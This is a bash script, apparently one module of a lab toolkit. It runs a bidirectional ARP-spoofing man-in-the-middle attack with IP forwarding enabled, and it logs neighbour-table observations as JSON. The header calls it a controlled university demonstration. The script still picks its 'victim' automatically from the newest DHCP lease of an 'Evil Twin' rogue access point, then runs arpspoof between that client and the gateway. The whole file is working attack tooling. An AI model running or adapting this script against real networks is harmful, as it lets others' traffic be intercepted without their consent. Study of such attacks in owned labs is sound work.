#!/usr/bin/env bash
#
# arp_spoof_setup.sh - Controlled Lab ARP Telemetry & Spoofing Module
# Scoped for university demonstration on owned lab hardware and test device.
#

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
LAB_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
CONFIG_FILE="$LAB_ROOT/config.env"
OUTPUT_DIR="$LAB_ROOT/outputs/arp"
LOG_FILE="$OUTPUT_DIR/arp_spoof.log"
STREAM_FILE="$OUTPUT_DIR/arp_stream.jsonl"

mkdir -p "$OUTPUT_DIR"

# 1. Cleanly source lab/config.env when present
if [ -f "$CONFIG_FILE" ]; then
    set -a
    . "$CONFIG_FILE"
    set +a
fi

# Shared reference-counted ip_forward guard (coordinates with net_forward so the
# victim never loses connectivity when the two modules stop in any order).
# shellcheck disable=SC1090
. "$LAB_ROOT/core/ip_forward_guard.sh"

if [ "$(id -u)" -ne 0 ]; then
    echo "[!] Root privileges required for ARP lab module." >&2
    exit 1
fi

# 2. Interface resolution with safe fallback (do not overload $1 with both IFACE and TARGET_IP)
IFACE="${LAB_IFACE:-}"
if [ -z "$IFACE" ] || [ ! -d "/sys/class/net/$IFACE" ]; then
    IFACE=""
    if [ -d /sys/class/net ]; then
        for net_if in /sys/class/net/*; do
            iname="$(basename "$net_if")"
            if [ "$iname" != "lo" ] && [ "$iname" != "${MON_IFACE:-}" ] && [[ "$iname" != mon* ]]; then
                IFACE="$iname"
                break
            fi
        done
    fi
fi
IFACE="${IFACE:-eth0}"

TARGET_IP="${TARGET_CLIENT_IP:-${TARGET_CLIENT:-${1:-}}}"

# 3. Auto-detect default gateway from lab interface/route if unset
DETECTED_GW="$(ip -4 route show dev "$IFACE" 2>/dev/null | awk '/default/ {print $3}' | head -n 1 || true)"
if [ -z "$DETECTED_GW" ]; then
    # Fallback to .1 in local subnet
    LOCAL_IP="$(ip -4 addr show dev "$IFACE" 2>/dev/null | awk '/inet / {print $2}' | cut -d/ -f1 | head -n 1 || true)"
    if [ -n "$LOCAL_IP" ]; then
        DETECTED_GW="$(echo "$LOCAL_IP" | awk -F. '{print $1"."$2"."$3".1"}')"
    fi
fi
GATEWAY_IP="${GATEWAY_IP:-${2:-${DETECTED_GW:-192.168.4.1}}}"

# Auto-target: if no client IP was given, pick the most recent device that joined the
# Evil Twin from its DHCP lease file, so the victim is resolved automatically each run
# (the leased address changes every time) instead of being pinned in config.env.
# dnsmasq lease line format: <expiry> <mac> <ip> <hostname> <clientid>.
if [ -z "$TARGET_IP" ]; then
    LEASE_FILE="$LAB_ROOT/outputs/mitm/dhcp_leases.log"
    if [ -f "$LEASE_FILE" ]; then
        AUTO_CLIENT="$(awk 'NF>=3 && $3 ~ /^([0-9]{1,3}\.){3}[0-9]{1,3}$/ {ip=$3} END{print ip}' "$LEASE_FILE" 2>/dev/null || true)"
        if [ -n "$AUTO_CLIENT" ] && [ "$AUTO_CLIENT" != "$GATEWAY_IP" ]; then
            TARGET_IP="$AUTO_CLIENT"
            echo "[*] Auto-resolved victim from latest DHCP lease: $TARGET_IP"
        fi
    fi
fi

echo "[*] Initializing ARP Lab Module on $IFACE..."
echo "  - Interface:   $IFACE"
echo "  - Target IP:   ${TARGET_IP:-<Auto/Unset>}"
echo "  - Gateway IP:  $GATEWAY_IP"
echo "  - Output:      $STREAM_FILE"

# 4. Ensure dependencies available (fail fast, no silent apt-get)
for cmd in ip jq; do
    if ! command -v "$cmd" >/dev/null 2>&1; then
        echo "[ERROR] Missing required dependency '$cmd'." >&2
        exit 127
    fi
done

ARP_PID=""
MON_PID=""

# 5. Clean signal trap handle
cleanup() {
    echo ""
    echo "[*] Cleaning up ARP module and restoring neighbor tables..."
    trap - EXIT SIGINT SIGTERM

    for pid in "$ARP_PID" "$MON_PID"; do
        if [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null; then
            kill "$pid" 2>/dev/null || true
            wait "$pid" 2>/dev/null || true
        fi
    done

    pkill -f "arpspoof -i $IFACE" 2>/dev/null || true
    # Release our ip_forward reference (no-op if we never enabled it); the guard
    # restores the original only when net_forward has also let go.
    ipfwd_release

    local ts
    ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
    jq -c -n --unbuffered \
        --arg module "arp" \
        --arg event "arp_module_stopped" \
        --arg timestamp "$ts" \
        --arg iface "$IFACE" \
        '{
            "module": $module,
            "event": $event,
            "timestamp": $timestamp,
            "interface": $iface
        }' >> "$STREAM_FILE"

    echo "[+] ARP module stopped cleanly."
    exit 0
}

trap cleanup EXIT SIGINT SIGTERM

# Emit module started event
ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
jq -c -n --unbuffered \
    --arg module "arp" \
    --arg event "arp_module_started" \
    --arg timestamp "$ts" \
    --arg iface "$IFACE" \
    --arg target "$TARGET_IP" \
    --arg gateway "$GATEWAY_IP" \
    '{
        "module": $module,
        "event": $event,
        "timestamp": $timestamp,
        "interface": $iface,
        "target_ip": $target,
        "gateway_ip": $gateway
    }' >> "$STREAM_FILE"

# 6. Stream live neighbor/ARP table observations and interface status
(
    declare -A SEEN_NEIGHBORS
    while true; do
        # Stream interface operational state
        if [ -f "/sys/class/net/$IFACE/operstate" ]; then
            if_state="$(cat "/sys/class/net/$IFACE/operstate" 2>/dev/null || echo "unknown")"
            now_ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
            jq -c -n --unbuffered \
                --arg module "arp" \
                --arg event "arp_interface_status" \
                --arg timestamp "$now_ts" \
                --arg iface "$IFACE" \
                --arg operstate "$if_state" \
                '{
                    "module": $module,
                    "event": $event,
                    "timestamp": $timestamp,
                    "interface": $iface,
                    "operstate": $operstate
                }' >> "$STREAM_FILE"
        fi

        # Parse ip neigh across active non-monitor interfaces so real LAN + AP neighbors are visible
        while IFS= read -r line; do
            [ -z "$line" ] && continue
            [[ "$line" == arp:* ]] && continue
            [[ "$line" == *"no match found"* ]] && continue
            now_ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
            # Extract IP, MAC (lladdr), dev, State if available
            ip_val="$(awk '{print $1}' <<< "$line")"
            [[ ! "$ip_val" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]] && continue
            mac_val=""
            [[ "$line" =~ lladdr[[:space:]]+([0-9a-fA-F:]{17}) ]] && mac_val="${BASH_REMATCH[1]}"
            dev_val="$IFACE"
            [[ "$line" =~ dev[[:space:]]+([^[:space:]]+) ]] && dev_val="${BASH_REMATCH[1]}"
            state_val="$(awk '{print $NF}' <<< "$line")"

            neigh_key="$ip_val|$mac_val|$state_val|$dev_val"
            if [ -n "${SEEN_NEIGHBORS[$neigh_key]:-}" ]; then
                continue
            fi
            SEEN_NEIGHBORS["$neigh_key"]=1

            jq -c -n --unbuffered \
                --arg module "arp" \
                --arg event "arp_neighbor_entry" \
                --arg timestamp "$now_ts" \
                --arg iface "$dev_val" \
                --arg ip "$ip_val" \
                --arg mac "$mac_val" \
                --arg state "$state_val" \
                --arg raw "$line" \
                '{
                    "module": $module,
                    "event": $event,
                    "timestamp": $timestamp,
                    "interface": $iface,
                    "ip": $ip,
                    "mac": $mac,
                    "state": $state,
                    "entry": $raw
                }' >> "$STREAM_FILE"
        done < <(ip neigh show 2>/dev/null || true)

        sleep 3
    done
) &
MON_PID=$!

# 7. Bidirectional MITM execution if target is specified (with IP forwarding enabled)
if [ -n "$TARGET_IP" ] && command -v arpspoof >/dev/null 2>&1; then
    ipfwd_acquire
    echo "[*] Running bidirectional arpspoof targeting $TARGET_IP <-> $GATEWAY_IP on $IFACE..."
    arpspoof -i "$IFACE" -t "$TARGET_IP" -r "$GATEWAY_IP" >> "$LOG_FILE" 2>&1 &
    ARP_PID=$!
else
    echo "[*] ARP module active in passive neighbor telemetry mode (Target IP unset or arpspoof idle)."
fi

while true; do
    sleep 2
done
